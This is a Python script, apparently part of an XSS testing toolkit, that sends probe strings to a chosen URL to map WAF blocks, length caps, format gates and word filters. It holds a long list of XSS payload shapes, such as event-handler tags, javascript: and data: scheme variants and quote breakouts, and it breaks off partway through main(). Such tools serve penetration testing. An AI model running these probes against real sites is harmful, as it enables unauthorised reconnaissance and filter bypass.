#!/usr/bin/env python3
"""
send_payloads.py — Layer A (characters) & Layer B/C (keywords/junctions) probe sender.

Features:
  - Indexed non-colliding boundary tokens (`make_boundaries`)
  - Automatic request-level block bisection (`_bisect`) with 429/503 backoff
  - Partial-reflection truncation recovery & `NUMERIC_PROBE_MARKER` letter-stripper detection
  - Optional headless Chromium DOM sink & execution capture (`--render`)
  - Single-character escalation probe (`--isolate`)
"""
from __future__ import annotations

import argparse
import base64
from concurrent.futures import ThreadPoolExecutor
import contextlib
from datetime import datetime
import io
import json
import os
import re
import secrets
import sys
import time
from typing import Any, Sequence

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from core.boundary import (  # noqa: E402
    build_probe_string as _probe_string,
    extract_indexed_items as _extract_indexed,
    keyword_items,
    make_boundaries,
    random_tag_name,
)
from core.context import inspect_reflection_point  # noqa: E402
from core.constants import (  # noqa: E402
    CHARACTERS,
    DEFAULT_UA as UA,
    KEYWORDS,
    MARKER_END,
    MARKER_START,
    NUMERIC_PROBE_MARKER,
    PLACEHOLDER,
    PROBE_CHARS,
    RENDER_HOOK_JS,
    SEPARATOR,
)
from core.transport import (  # noqa: E402
    expand_spec,
    fetch_rendered,
    get_last_response_headers,
    send_curl,
    send_curl_meta,
    send_spec,
)
from core.types import RequestSpec, normalize_method  # noqa: E402
from log_utils import new_log_path  # noqa: E402

_MARKER_SPAN_RE = re.compile(
    re.escape(MARKER_START) + r"(.*?)" + re.escape(MARKER_END), re.DOTALL
)
_SHORT_MARKER_SPAN_RE = re.compile(
    re.escape(MARKER_START) + r"(.{0,200}?)" + re.escape(MARKER_END), re.DOTALL
)


def _captured(fn: Any, *args: Any, **kwargs: Any) -> str:
    """Run `fn` with its stdout captured, returning the captured text.

    Lets independent probes run on worker threads while the terminal output
    is replayed in a fixed order afterwards — identical to the sequential
    flow (log files remain the source of truth)."""
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        fn(*args, **kwargs)
    return buf.getvalue()


def _bisect(
    spec: RequestSpec,
    items: Sequence[tuple[str, str]],
    out: list[dict[str, Any]],
    budget: list[int],
    body_encode: str = "raw",
) -> None:
    """Recursively bisect `items` to attribute which specific token(s)
    triggered a WAF request-level block (deny page)."""
    if not items:
        return
    if budget[0] <= 0:
        out += [
            {"name": n, "expected": v, "got": None, "verdict": "unresolved"}
            for n, v in items
        ]
        return
    s, seps = _probe_string(items)
    body, status = send_spec(spec, s, body_encode=body_encode)
    for attempt in range(3):
        if status not in ("429", "503"):
            break
        delay = min(4.0, 0.3 * (2 ** attempt)) + (
            secrets.randbelow(200) / 1000.0
        )
        time.sleep(delay)
        body, status = send_spec(spec, s, body_encode=body_encode)
    budget[0] -= 1
    m = _MARKER_SPAN_RE.search(body)
    if m:
        parts = _extract_indexed(m.group(1), seps, len(items))
        for (n, v), got in zip(items, parts):
            out.append(
                {
                    "name": n,
                    "expected": v,
                    "got": got,
                    "verdict": (
                        "passed"
                        if got == v
                        else "indeterminate"
                        if got is None
                        else "transformed"
                    ),
                }
            )
        return
    if status in ("429", "503"):
        out += [
            {
                "name": n,
                "expected": v,
                "got": None,
                "verdict": "unresolved",
                "status": status,
            }
            for n, v in items
        ]
        return
    if len(items) == 1:
        out.append(
            {
                "name": items[0][0],
                "expected": items[0][1],
                "got": None,
                "verdict": "blocked",
                "status": status,
            }
        )
        return
    mid = len(items) // 2
    _bisect(spec, items[:mid], out, budget, body_encode)
    _bisect(spec, items[mid:], out, budget, body_encode)


def send_probe(
    spec: RequestSpec,
    items: Sequence[tuple[str, str]],
    vuln_name: str,
    kind: str,
    render: bool = False,
    body_encode: str = "raw",
) -> None:
    """Send a bounded multi-item probe and persist the response HTML +
    optional block/truncation attribution JSON."""
    input_str, seps = _probe_string(items)
    print(f"{kind}: {input_str}")
    url, data, headers = expand_spec(spec, input_str, body_encode=body_encode)
    print(f"{spec.method}: {url}")
    if data is not None:
        print(f"Body:  {data}")
    rmeta: dict[str, Any] = {"sinks": [], "fired": []}
    http_status = "200"

    if render and (spec.method.upper() != "GET" or data is not None):
        print(
            "[RENDER_SKIP] headless render only supports GET navigation — "
            "POST/body probes use the static fetch path"
        )
        render = False

    if render:
        try:
            response, rmeta = fetch_rendered(url)
        except Exception as e:
            print(f"[RENDER_ERROR] {e}")
            print(
                "hint: pip install playwright && playwright install chromium"
            )
            return
        print(
            f"Rendered DOM: {len(response)} chars | "
            f"sinks: {sorted({n for n, _ in rmeta['sinks']}) or 'none'} | "
            f"fired: {rmeta['fired'] or 'none'}"
        )
    else:
        response, http_status = send_curl_meta(
            url, method=spec.method, data=data, headers=headers
        )
        print(f"Response length: {len(response)} (HTTP {http_status})")

    html_file = new_log_path(vuln_name, "html")
    with open(html_file, "w", encoding="utf-8") as f:
        f.write("<!-- generated_by: send_payloads.py -->\n")
        f.write(f"<!-- generated_at: {datetime.now().isoformat()} -->\n")
        f.write(f"<!-- probe_mode: {'render' if render else 'curl'} -->\n")
        f.write(f"<!-- input_sent: {input_str} -->\n")
        f.write("<!-- separator: indexed -->\n")
        f.write(f"<!-- seps_json: {json.dumps(seps)} -->\n")
        f.write(f"<!-- items_json: {json.dumps(list(items))} -->\n")
        f.write(
            f"<!-- {kind.lower()}_names: {', '.join(n for n, _ in items)} -->\n"
        )
        f.write(f"<!-- url: {url} -->\n")
        f.write(f"<!-- http_method: {spec.method} -->\n")
        if spec.data is not None:
            f.write(f"<!-- data_template: {spec.data} -->\n")
        csp_hdr = (
            get_last_response_headers().get("content-security-policy", "")
            if not render
            else ""
        )
        if csp_hdr:
            f.write(f"<!-- csp: {csp_hdr} -->\n")
        f.write(f"<!-- response_length: {len(response)} -->\n")
        if render:
            sinks_b64 = base64.b64encode(
                json.dumps(rmeta["sinks"]).encode()
            ).decode()
            f.write(f"<!-- sinks_b64: {sinks_b64} -->\n")
            f.write(f"<!-- fired_json: {json.dumps(rmeta['fired'])} -->\n")
        f.write(response)
    print(f"Saved: {html_file}\n")

    full_match = _MARKER_SPAN_RE.search(response)
    if not render and not full_match:
        pre_verdicts: list[dict[str, Any]] = []
        tail_items = list(items)
        max_len: int | None = None
        p_start = response.find(MARKER_START + seps[0]) if seps else -1
        if p_start >= 0:
            seg = response[p_start + len(MARKER_START) :]
            bpos = [seg.find(b) for b in seps]
            k = 0
            for i in range(len(items)):
                if bpos[i] >= 0 and bpos[i + 1] > bpos[i]:
                    got = seg[bpos[i] + len(seps[i]) : bpos[i + 1]]
                    n, v = items[i]
                    pre_verdicts.append(
                        {
                            "name": n,
                            "expected": v,
                            "got": got,
                            "verdict": "passed" if got == v else "transformed",
                        }
                    )
                    k = i + 1
                else:
                    break
            if k > 0:
                tail_items = list(items[k:])
                max_len = len(MARKER_START) + bpos[k] + len(seps[k])
                print(
                    f"[ANOMALY] Partial reflection (MARKER_END missing) — "
                    f"recovered {k}/{len(items)} leading item(s) "
                    f"(~{max_len} chars before cut)."
                )
        if not pre_verdicts:
            print(
                "[ANOMALY] No complete markers in response — possible "
                "request-level block (deny page) or truncation. Checking "
                "baseline reflection…"
            )
        base = MARKER_START + secrets.token_hex(4) + MARKER_END
        bbody, bstatus = send_spec(spec, base, body_encode=body_encode)
        base_ok = bool(_MARKER_SPAN_RE.search(bbody))
        attrib: dict[str, Any] = {
            "generated_by": "send_payloads.py",
            "generated_at": datetime.now().isoformat(),
            "url": spec.url,
            "method": spec.method,
            "data_template": spec.data,
            "kind": kind,
            "http_status": http_status,
            "baseline_status": bstatus,
            "baseline_reflects": base_ok,
            "baseline_marker": base,
            "baseline_body": bbody,
            "max_len": max_len,
        }
        if base_ok or pre_verdicts:
            verdicts = list(pre_verdicts)
            if tail_items:
                print(
                    f"          bisecting {len(tail_items)} remaining item(s)…"
                )
                max_b = 2 * len(tail_items) + 16
                budget = [max_b]
                _bisect(spec, tail_items, verdicts, budget, body_encode)
                used_reqs = max_b - budget[0]
            else:
                used_reqs = 0
            blocked = [
                v["name"] for v in verdicts if v["verdict"] == "blocked"
            ]
            attrib["verdicts"] = verdicts
            print(
                f"          blocked: {blocked or 'none'} "
                f"({used_reqs} probe requests)"
            )
        else:
            attrib["verdicts"] = []
            nbody, nstatus = send_spec(
                spec, NUMERIC_PROBE_MARKER, body_encode=body_encode
            )
            num_ok = (
                NUMERIC_PROBE_MARKER in nbody
                and NUMERIC_PROBE_MARKER not in bbody
            )
            attrib["numeric_reflects"] = num_ok
            attrib["numeric_status"] = nstatus
            if num_ok:
                attrib["baseline_body"] = nbody
                attrib["baseline_marker"] = NUMERIC_PROBE_MARKER
                print(
                    f"          numeric probe ({NUMERIC_PROBE_MARKER}) "
                    "REFLECTS -> letter-stripping filter detected!"
                )
            else:
                print(
                    "          baseline does NOT reflect -> dead surface / "
                    "blanket block; per-item attribution impossible"
                )
        apath = html_file.replace(".html", "_attribution.json")
        with open(apath, "w", encoding="utf-8") as f:
            json.dump(attrib, f, indent=2, ensure_ascii=False)
        print(f"Saved: {apath}\n")


def send_ctx_probe(spec: RequestSpec) -> None:
    """Send an inert alphanumeric context marker and persist the response.

    Unlike the syntax-bearing probe payloads, this marker cannot distort the
    DOM it reflects into — `check_reflection.py` walks the saved
    `*-xss_ctx.html` to label each reflection point with DOM-parse truth,
    overriding the lexical guess when the file's target matches."""
    marker = MARKER_START + secrets.token_hex(4) + MARKER_END
    url, data, headers = expand_spec(spec, marker)
    print(f"Ctx marker: {marker}")
    print(f"{spec.method}: {url}")
    if data is not None:
        print(f"Body:  {data}")
    response, http_status = send_curl_meta(
        url, method=spec.method, data=data, headers=headers
    )
    print(f"Response length: {len(response)} (HTTP {http_status})")

    html_file = new_log_path("xss_ctx", "html")
    with open(html_file, "w", encoding="utf-8") as f:
        f.write("<!-- generated_by: send_payloads.py -->\n")
        f.write(f"<!-- generated_at: {datetime.now().isoformat()} -->\n")
        f.write("<!-- probe_mode: ctx -->\n")
        f.write(f"<!-- ctx_marker: {marker} -->\n")
        f.write(f"<!-- input_sent: {marker} -->\n")
        f.write(f"<!-- spec_url: {spec.url} -->\n")
        f.write(f"<!-- url: {url} -->\n")
        f.write(f"<!-- http_method: {spec.method} -->\n")
        if spec.data is not None:
            f.write(f"<!-- data_template: {spec.data} -->\n")
        f.write(f"<!-- response_length: {len(response)} -->\n")
        f.write(response)
    print(f"Saved: {html_file}\n")


def _reflects_verbatim(
    spec: RequestSpec, frag: str, body_encode: str = "raw"
) -> bool:
    """One-request shape pre-probe: returns `True` if `frag` is reflected
    verbatim in every occurrence bounded by the markers."""
    probe = MARKER_START + frag + MARKER_END
    url, data, headers = expand_spec(spec, probe, body_encode=body_encode)
    segs = _SHORT_MARKER_SPAN_RE.findall(
        send_curl(url, method=spec.method, data=data, headers=headers)
    )
    return bool(segs) and all(s == frag for s in segs)


def parens_ok(spec: RequestSpec, body_encode: str = "raw") -> bool:
    return _reflects_verbatim(spec, "(1)", body_encode)


def tick_ok(spec: RequestSpec, body_encode: str = "raw") -> bool:
    return _reflects_verbatim(spec, "`1`", body_encode)


def _tick_call_variants(
    items: Sequence[tuple[str, str]],
) -> list[tuple[str, str]]:
    """Swap `()` -> `` `1` `` inside `gen_*` shape probes when parens are dead."""
    out: list[tuple[str, str]] = []
    for name, value in items:
        if name.startswith("gen_") and name != "gen_call" and "(" in value:
            value = value.replace("(1)", "`1`").replace("()", "`1`")
        out.append((name, value))
    return out


def _bare_call_variants(
    items: Sequence[tuple[str, str]],
) -> list[tuple[str, str]]:
    """Strip call syntax from `gen_*` shape probes when both `()` and `` ` `` are dead."""
    out: list[tuple[str, str]] = []
    for name, value in items:
        if name.startswith("gen_") and name not in ("gen_call", "gen_tick"):
            for dead in ("(1)", "()", "`1`"):
                value = value.replace(dead, "")
        out.append((name, value))
    return out


_LENPROBE_SIZES: tuple[int, ...] = (256, 128, 64, 32, 16)


def lenprobe(spec: RequestSpec, body_encode: str = "raw") -> None:
    """Descending input-length probe: find the strict-length cap by
    reflecting `MARKER + digit filler + MARKER` at 256 -> 16 chars.

    Biggest-first, per the economics of strict-length filters: a fully
    reflected span at size N means the cap is >= N; a truncated span
    *measures* the cap directly (surviving prefix = cut point); an absent
    span is a request-level rejection -> try the next smaller size.
    Digits are used as filler because letter-stripping filters leave them
    alone.
    """
    print("Length probe: descending 256 -> 16")
    results: list[dict[str, Any]] = []
    cap: int | None = None
    cap_floor: int | None = None
    for size in _LENPROBE_SIZES:
        fill = size - len(MARKER_START) - len(MARKER_END)
        if fill <= 0:
            continue
        probe = MARKER_START + "1" * fill + MARKER_END
        body, status = send_spec(spec, probe, body_encode=body_encode)
        if _MARKER_SPAN_RE.search(body):
            results.append(
                {"size": size, "outcome": "full", "status": status}
            )
            cap_floor = size
            print(f"  [LEN] size={size:<4} full reflection")
            break
        p = body.find(MARKER_START)
        if p >= 0:
            tail = p + len(MARKER_START)
            kept = 0
            while body[tail + kept : tail + kept + 1] == "1":
                kept += 1
            measured = len(MARKER_START) + kept
            cap = measured if cap is None else min(cap, measured)
            results.append(
                {
                    "size": size,
                    "outcome": "truncated",
                    "kept": measured,
                    "status": status,
                }
            )
            print(f"  [LEN] size={size:<4} truncated -> cap ~= {measured}")
            continue
        results.append(
            {"size": size, "outcome": "absent", "status": status}
        )
        print(f"  [LEN] size={size:<4} no reflection (HTTP {status})")

    max_len = cap if cap is not None else cap_floor
    if cap is not None:
        verdict = f"length cap ~= {cap} chars"
    elif cap_floor is not None:
        verdict = f"no cap seen up to {cap_floor} chars"
    else:
        verdict = "no reflection at any size — block is not length-driven"
    print(f"  [LEN] verdict: {verdict}")

    out_file = new_log_path("xss_lenprobe", "json")
    with open(out_file, "w", encoding="utf-8") as f:
        json.dump(
            {
                "generated_by": "send_payloads.py --lenprobe",
                "generated_at": datetime.now().isoformat(),
                "url": spec.url,
                "method": spec.method,
                "data_template": spec.data,
                "results": results,
                "max_len": max_len,
                "verdict": verdict,
            },
            f,
            indent=2,
            ensure_ascii=False,
        )
    print(f"Saved: {out_file}\n")


_FMTGATE_ITEMS: list[tuple[str, str]] = [
    # Control: a plain value — its absence while format-shaped values
    # reflect is the signature of a strict input validator.
    ("plain", "aa11bb22"),
    # RFC 5321 quoted-local-part + plain address — FILTER_VALIDATE_EMAIL.
    ("email_form", "a@b.co"),
    ("email_quote", '"x"@b.co'),
    # scheme://host shapes — FILTER_VALIDATE_URL. `url_java` keeps the
    # javascript: scheme while satisfying the host requirement.
    ("url_form", "http://a.b"),
    ("url_java", "javascript://a.b"),
]


def fmtgate_probe(spec: RequestSpec, body_encode: str = "raw") -> None:
    """Strict input-format probe: send format-shaped values *standalone* —
    format validators reject whole combined probe strings, so unlike keyword
    items these must each occupy the parameter alone. No markers are added;
    a value either echoes verbatim or it does not.
    """
    print("Format-gate probe: standalone format-shaped values")
    results: list[dict[str, Any]] = []
    for name, value in _FMTGATE_ITEMS:
        body, status = send_spec(spec, value, body_encode=body_encode)
        reflected = value in body
        row: dict[str, Any] = {
            "name": name,
            "value": value,
            "reflected": reflected,
            "status": status,
        }
        if reflected:
            # A surviving format-shaped value is the only window into the
            # gated sink — record where it landed so the composer still
            # learns context/quote when the big probe was rejected.
            ctxs, q, _closer, hints = inspect_reflection_point(body, value)
            row["contexts"] = ctxs
            row["quote"] = q
            if hints:
                row["js_hints"] = hints
        results.append(row)
        print(
            f"  [FMT] {name:<12} {'reflected' if reflected else 'NOT reflected'}"
            f" (HTTP {status})"
        )

    # Per-char grammar probe: the combined probe string never reaches a
    # format-gated sink, so capability chars are measured *inside* a valid
    # shape instead — `"a{ch}b"@x.y` stays RFC-valid for most specials.
    # Each row is an honest observed-survival measurement inside the gated
    # grammar, feeding scores the way normal probe rows would.
    if next(r for r in results if r["name"] == "email_quote")["reflected"]:
        print("  [FMT] email-gate char probes (inside quoted local part)")
        for i, ch in enumerate(sorted(PROBE_CHARS) + [" "]):
            value = f'"a{ch}b"@x.y'
            body, status = send_spec(spec, value, body_encode=body_encode)
            reflected = value in body
            results.append(
                {
                    "name": f"ec_{i:02d}",
                    "char": ch,
                    "value": value,
                    "reflected": reflected,
                    "status": status,
                }
            )
            print(
                f"        {ch!r:<5} {'reflected' if reflected else 'NOT reflected'}"
                f" (HTTP {status})"
            )
    if next(r for r in results if r["name"] == "url_form")["reflected"]:
        print("  [FMT] url-gate char probes (inside URL path)")
        for i, ch in enumerate(sorted(PROBE_CHARS) + [" ", "%"]):
            value = f"http://a.b/{ch}"
            body, status = send_spec(spec, value, body_encode=body_encode)
            reflected = value in body
            results.append(
                {
                    "name": f"uc_{i:02d}",
                    "char": ch,
                    "value": value,
                    "reflected": reflected,
                    "status": status,
                }
            )
            print(
                f"        {ch!r:<5} {'reflected' if reflected else 'NOT reflected'}"
                f" (HTTP {status})"
            )

    plain = next(r for r in results if r["name"] == "plain")["reflected"]
    verdict_parts: list[str] = []
    if not plain:
        for name in ("email_form", "email_quote", "url_form", "url_java"):
            if next(r for r in results if r["name"] == name)["reflected"]:
                verdict_parts.append(name)
    verdict = (
        "format-gated input — surviving shapes: " + ", ".join(verdict_parts)
        if verdict_parts
        else (
            "no format gate detected"
            if plain
            else "nothing reflected — block is not format-driven"
        )
    )
    print(f"  [FMT] verdict: {verdict}")

    out_file = new_log_path("xss_fmtgate", "json")
    with open(out_file, "w", encoding="utf-8") as f:
        json.dump(
            {
                "generated_by": "send_payloads.py --fmtgate",
                "generated_at": datetime.now().isoformat(),
                "url": spec.url,
                "method": spec.method,
                "data_template": spec.data,
                "results": results,
                "verdict": verdict,
            },
            f,
            indent=2,
            ensure_ascii=False,
        )
    print(f"Saved: {out_file}\n")


_WORDGATE_TOKENS: list[tuple[str, str]] = [
    # (kw name, probe sent standalone) — names reuse the existing
    # keyword-probe keys so word-gate results slot straight into the same
    # kw mask. Structural probes are composite shapes: a word filter that
    # drops `svg`/`onerror` honestly fails them, one that only checks
    # alpha tokens lets non-word structure through untouched.
    # Controls — nonce-looking tokens a dictionary filter should DROP.
    ("onerror", "onerror"), ("onfocus", "onfocus"), ("onload", "onload"),
    ("svg_tag", "svg"), ("img_tag", "img"), ("details_tag", "details"),
    ("iframe_tag", "iframe"), ("video_tag", "video"),
    # Structural keyword probes — same shapes the combined probe would
    # have carried, sent alone because the word filter eats boundaries.
    ("script_tag", "<script>"), ("close_script", "</script>"),
    ("gen_script", "<script>x</script>"),
    ("gen_handler", "x onerror=x"), ("gen_jsurl", "javascript:x"),
    ("javascript_proto", "javascript:"), ("data_proto", "data:"),
    ("entity_lt", "&lt;"), ("comment_close", "-->"),
    ("gen_call", "alert(1)"), ("gen_tick", "alert`1`"),
    ("gen_break_dquote", '"onerror=x'), ("gen_break_squote", "'onerror=x"),
    ("semicolon", "a;b"), ("comma", "a,b"), ("dot", "a.b"),
    ("plus", "a+b"), ("minus", "a-b"), ("star", "a*b"), ("pipe", "a|b"),
    ("amp", "a&b"), ("caret", "a^b"), ("bang", "a!b"), ("quest", "a?b"),
    ("eq", "a=b"), ("braces", "a{b"), ("interp", "a${b"), ("newline", "a\nb"),
    # English-word event handlers that pass word validation (Brute Logic
    # spell-checking case) — the surviving set becomes kw flags.
    ("oncut", "oncut"), ("oncopy", "oncopy"), ("onblur", "onblur"),
    ("onshow", "onshow"), ("onplay", "onplay"), ("onhelp", "onhelp"),
    ("ondrag", "ondrag"), ("ondrop", "ondrop"), ("onreset", "onreset"),
    ("onsubmit", "onsubmit"), ("onsearch", "onsearch"),
    ("onpaste", "onpaste"), ("onfocusin", "onfocusin"),
    # Remaining handler vocabulary the composer gates on — unprobed keys
    # default True and would emit families that die in the word filter.
    ("ontoggle", "ontoggle"), ("onloadstart", "onloadstart"),
    ("onbegin", "onbegin"), ("onpageshow", "onpageshow"),
    ("onmouseover", "onmouseover"), ("onclick", "onclick"),
    ("onmouseenter", "onmouseenter"), ("onmouseleave", "onmouseleave"),
    ("oncontextmenu", "oncontextmenu"), ("ondblclick", "ondblclick"),
    # Word-safe tag/attribute names.
    ("title_tag", "title"), ("form_tag", "form"), ("main_tag", "main"),
    ("header_tag", "header"), ("table_tag", "table"),
    ("input_tag", "input"), ("select_tag", "select"),
    ("textarea_tag", "textarea"), ("keygen_tag", "keygen"),
    ("audio_tag", "audio"), ("animate_tag", "animate"),
    ("object_tag", "object"), ("body_tag", "body"), ("xss_tag", "xss"),
    ("marquee_tag", "marquee"), ("style_tag", "style"),
    ("noscript_tag", "noscript"), ("template_tag", "template"),
    ("xmp_tag", "xmp"), ("noembed_tag", "noembed"),
    ("noframes_tag", "noframes"), ("a_tag", "a"), ("frame_tag", "frame"),
    ("applet_tag", "applet"), ("link_tag", "link"), ("meta_tag", "meta"),
    ("accesskey", "accesskey"), ("tabindex", "tabindex"),
    ("autofocus", "autofocus"), ("src", "src"),
    ("type", "type"), ("open", "open"),
    ("alert", "alert"), ("confirm", "confirm"),
    ("prompt", "prompt"), ("print", "print"),
    # Pair composites — tag+handler shapes die with either token.
    ("pair_img_onerror", "img src=x onerror=x"),
    ("pair_svg_onload", "svg onload=x"),
    ("pair_details_ontoggle", "details open ontoggle=x"),
    ("pair_body_onload", "body onload=x"),
    ("pair_iframe_onload", "iframe onload=x"),
    ("pair_video_onerror", "video src=x onerror=x"),
    ("pair_audio_onerror", "audio src=x onerror=x"),
    ("pair_video_onloadstart", "video src=x onloadstart=x"),
    ("pair_audio_onloadstart", "audio src=x onloadstart=x"),
    ("pair_body_onpageshow", "body onpageshow=x"),
    ("pair_animate_onbegin", "svg><animate attributeName=x onbegin=x"),
    ("pair_input_onerror", "input onerror=x"),
    ("pair_script_onerror", "script src=x onerror=x"),
    ("pair_keygen_onfocus", "keygen autofocus onfocus=x"),
    ("pair_select_onfocus", "select autofocus onfocus=x"),
    ("pair_textarea_onfocus", "textarea autofocus onfocus=x"),
    ("pair_xss_onfocus", "xss autofocus tabindex=1 onfocus=x"),
    ("pair_keygen_onfocusin", "keygen autofocus onfocusin=x"),
    ("pair_select_onfocusin", "select autofocus onfocusin=x"),
    ("pair_textarea_onfocusin", "textarea autofocus onfocusin=x"),
    ("pair_xss_onfocusin", "xss autofocus tabindex=1 onfocusin=x"),
    # Scheme-split javascript: probes and data: sink shapes.
    ("java_tab_ent", "java&Tab;script:x"), ("java_nl_ent", "java&NewLine;script:x"),
    ("java_tab_ref", "java&#x9;script:x"), ("java_nl_ref", "java&#xA;script:x"),
    ("java_raw_tab", "java\tscript:x"), ("java_raw_nl", "java\nscript:x"),
    ("data_html", "data:text/html,<svg onload=x>"),
    ("data_js", "data:text/javascript,x"),
    # Closing-tag and misc families.
    ("close_title", "</title>"), ("close_textarea", "</textarea>"),
    ("close_noscript", "</noscript>"), ("close_style", "</style>"),
    ("close_iframe", "</iframe>"), ("close_xmp", "</xmp>"),
    ("close_noembed", "</noembed>"), ("close_noframes", "</noframes>"),
    ("close_template", "</template>"),
    ("case_script", "<ScRiPt>"), ("case_onload", "OnLoAd"),
    ("case_proto", "JaVaScRiPt:x"),
    ("hex_ref", "&#x41;"), ("nosemi_ref", "&#x41"), ("char_ref", "&#65;"),
    ("double_url_lt", "%253C"), ("fullwidth_lt", "＜"),
    ("js_break_dquote", '"+x+"'), ("js_break_squote", "'+x+'"),
    ("proto_href", "a href=javascript:x"),
]


def wordgate_probe(spec: RequestSpec, body_encode: str = "raw") -> None:
    """Dictionary/spell-check probe: send each word token *standalone* —
    token filters rewrite or drop non-words, so boundary-indexed combined
    probes lose their separators and every item reads INDETERMINATE. A
    token either echoes verbatim or it does not. Capability chars are not
    alphabetic words, so they sail through the same gate — measured here
    too so the composer still gets scores when the combined probe died."""
    print("Word-gate probe: standalone word tokens + capability chars")
    results: list[dict[str, Any]] = []
    for name, value in (
        [("plain", "aa11bb22")]
        + [(f"wc_{i:02d}", ch) for i, ch in enumerate(sorted(PROBE_CHARS) + [" ", "=", "`", "(", ")", "%"])]
        + _WORDGATE_TOKENS
    ):
        body, status = send_spec(spec, value, body_encode=body_encode)
        reflected = value in body
        row: dict[str, Any] = {
            "name": name,
            "value": value,
            "reflected": reflected,
            "status": status,
        }
        if name.startswith("wc_"):
            row["char"] = value
        results.append(row)
        print(
            f"  [WORD] {name:<12} {'reflected' if reflected else 'NOT reflected'}"
            f" (HTTP {status})"
        )

    nonce_dead = all(
        not next(
            r for r in results if r["name"] == t
        )["reflected"]
        for t in ("onerror", "onfocus", "svg_tag")
    )
    word_alive = any(
        next(r for r in results if r["name"] == t)["reflected"]
        for t in (
            "oncut", "oncopy", "onblur", "onshow", "onplay", "onhelp",
            "ondrag", "ondrop", "onreset", "onsubmit", "onsearch",
            "onpaste",
        )
    )
    verdict = (
        "word-validation gate likely — nonce tokens dropped, word tokens pass"
        if nonce_dead and word_alive
        else "no word-validation gate detected"
    )
    print(f"  [WORD] verdict: {verdict}")

    out_file = new_log_path("xss_wordgate", "json")
    with open(out_file, "w", encoding="utf-8") as f:
        json.dump(
            {
                "generated_by": "send_payloads.py --wordgate",
                "generated_at": datetime.now().isoformat(),
                "url": spec.url,
                "method": spec.method,
                "data_template": spec.data,
                "results": results,
                "verdict": verdict,
            },
            f,
            indent=2,
            ensure_ascii=False,
        )
    print(f"Saved: {out_file}\n")


def isolate_probe(spec: RequestSpec, body_encode: str = "raw") -> None:
    """Escalation probe: send each character alone (`testing1<c>testing2`)."""
    print("Isolation mode: one request per character")

    def _fetch(name_char: tuple[str, str]) -> tuple[str, str, str, str]:
        name, char = name_char
        probe = MARKER_START + char + MARKER_END
        url, data, headers = expand_spec(spec, probe, body_encode=body_encode)
        return name, char, probe, send_curl(
            url, method=spec.method, data=data, headers=headers
        )

    with ThreadPoolExecutor(max_workers=min(6, len(CHARACTERS))) as ex:
        fetched = list(ex.map(_fetch, CHARACTERS))

    results: list[dict[str, Any]] = []
    for name, char, probe, response in fetched:
        reflected_ok = probe in response
        m = _SHORT_MARKER_SPAN_RE.search(response)
        got = m.group(1) if m else None
        if reflected_ok:
            verdict, status = "unchanged", 100
        elif got is not None:
            verdict, status = "transformed", 50
        else:
            verdict, status = "rejected", 0
        results.append(
            {
                "character_name": name,
                "character": char,
                "reflected": got,
                "verdict": verdict,
                "score": status,
            }
        )
        print(f"  {name:<15} {char!r:<6} -> {verdict} (got: {got!r})")

    out_file = new_log_path("xss_isolation", "json")
    with open(out_file, "w", encoding="utf-8") as f:
        json.dump(
            {
                "generated_by": "send_payloads.py --isolate",
                "generated_at": datetime.now().isoformat(),
                "url": spec.url,
                "method": spec.method,
                "data_template": spec.data,
                "results": results,
            },
            f,
            indent=2,
            ensure_ascii=False,
        )
    print(f"Saved: {out_file}\n")


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Send XSS test payloads to a target URL"
    )
    parser.add_argument(
        "--url",
        required=True,
        help=(
            f"Target URL with {PLACEHOLDER} placeholder "
            f'(example: --url="https://example.com/search?q={PLACEHOLDER}")'
        ),
    )
    parser.add_argument(
        "--probe2",
        action="store_true",
        help="also send the Layer B/C keyword-mask probe (saved as *-xss_keywords.html)",
    )
    parser.add_argument(
        "--isolate",
        action="store_true",
        help="escalation probe: send each character alone testing1<c>testing2 "
        "(saved as *-xss_isolation.json)",
    )
    parser.add_argument(
        "--lenprobe",
        action="store_true",
        help="descending input-length probe 256->128->64->32->16 to measure "
        "strict-length filters (saved as *-xss_lenprobe.json; merged into "
        "reflection analysis as max_len)",
    )
    parser.add_argument(
        "--fmtgate",
        action="store_true",
        help="strict input-format probe: standalone email/URL-shaped values "
        "to detect FILTER_VALIDATE_* gates (saved as *-xss_fmtgate.json; "
        "merged into reflection analysis as kw flags)",
    )
    parser.add_argument(
        "--wordgate",
        action="store_true",
        help="dictionary/spell-check probe: standalone word tokens to detect "
        "word-validation filters (saved as *-xss_wordgate.json; merged "
        "into reflection analysis as kw flags)",
    )
    parser.add_argument(
        "--ctxprobe",
        action="store_true",
        help="also send an inert alphanumeric context marker (saved as "
        "*-xss_ctx.html) — check_reflection.py DOM-parses it to label each "
        "reflection point with parser truth instead of lexical guesses",
    )
    parser.add_argument(
        "--render",
        action="store_true",
        help="fetch via headless chromium instead of curl to capture DOM sinks",
    )
    parser.add_argument(
        "--method",
        help="HTTP method — any verb: GET/POST/PUT/PATCH/DELETE/OPTIONS/"
        "QUERY (default: GET, or POST when --data is present)",
    )
    parser.add_argument(
        "--data",
        help=(
            f"Request body template containing {PLACEHOLDER} "
            "(implies POST; --content-type selects the body format)"
        ),
    )
    parser.add_argument(
        "--content-type",
        help=(
            "Content-Type for --data (default: "
            "application/x-www-form-urlencoded)"
        ),
    )
    parser.add_argument(
        "--data-urlencoded",
        action="store_true",
        help="percent-encode the payload when substituting inside --data "
        "(default: verbatim, curl --data semantics)",
    )
    parser.add_argument(
        "--json-escape",
        action="store_true",
        help="escape the payload as a JSON string literal when substituting "
        "inside --data (default: raw — JSON-string breakout is testable)",
    )
    parser.add_argument(
        "-H",
        "--header",
        action="append",
        default=[],
        metavar="Name: Value",
        help=f"custom request header (repeatable; value may contain "
        f"{PLACEHOLDER})",
    )
    args = parser.parse_args()

    custom_headers: dict[str, str] = {}
    for h in args.header:
        k, sep, v = h.partition(":")
        if not sep or not k.strip():
            print(f"Error: malformed -H header {h!r} (expected 'Name: Value')")
            return
        custom_headers[k.strip()] = v.strip()

    content_type = args.content_type or "application/x-www-form-urlencoded"
    try:
        method = normalize_method(args.method, has_body=args.data is not None)
    except ValueError as e:
        print(f"Error: {e}")
        return
    if method == "HEAD":
        print(
            "[!] HEAD responses carry no body — reflection cannot be "
            "observed; probe results will be empty"
        )
    spec = RequestSpec(
        method=method,
        url=args.url,
        data=args.data,
        content_type=content_type,
        headers=custom_headers,
    )
    body_encode = (
        "json"
        if args.json_escape and "json" in content_type.lower()
        else "url"
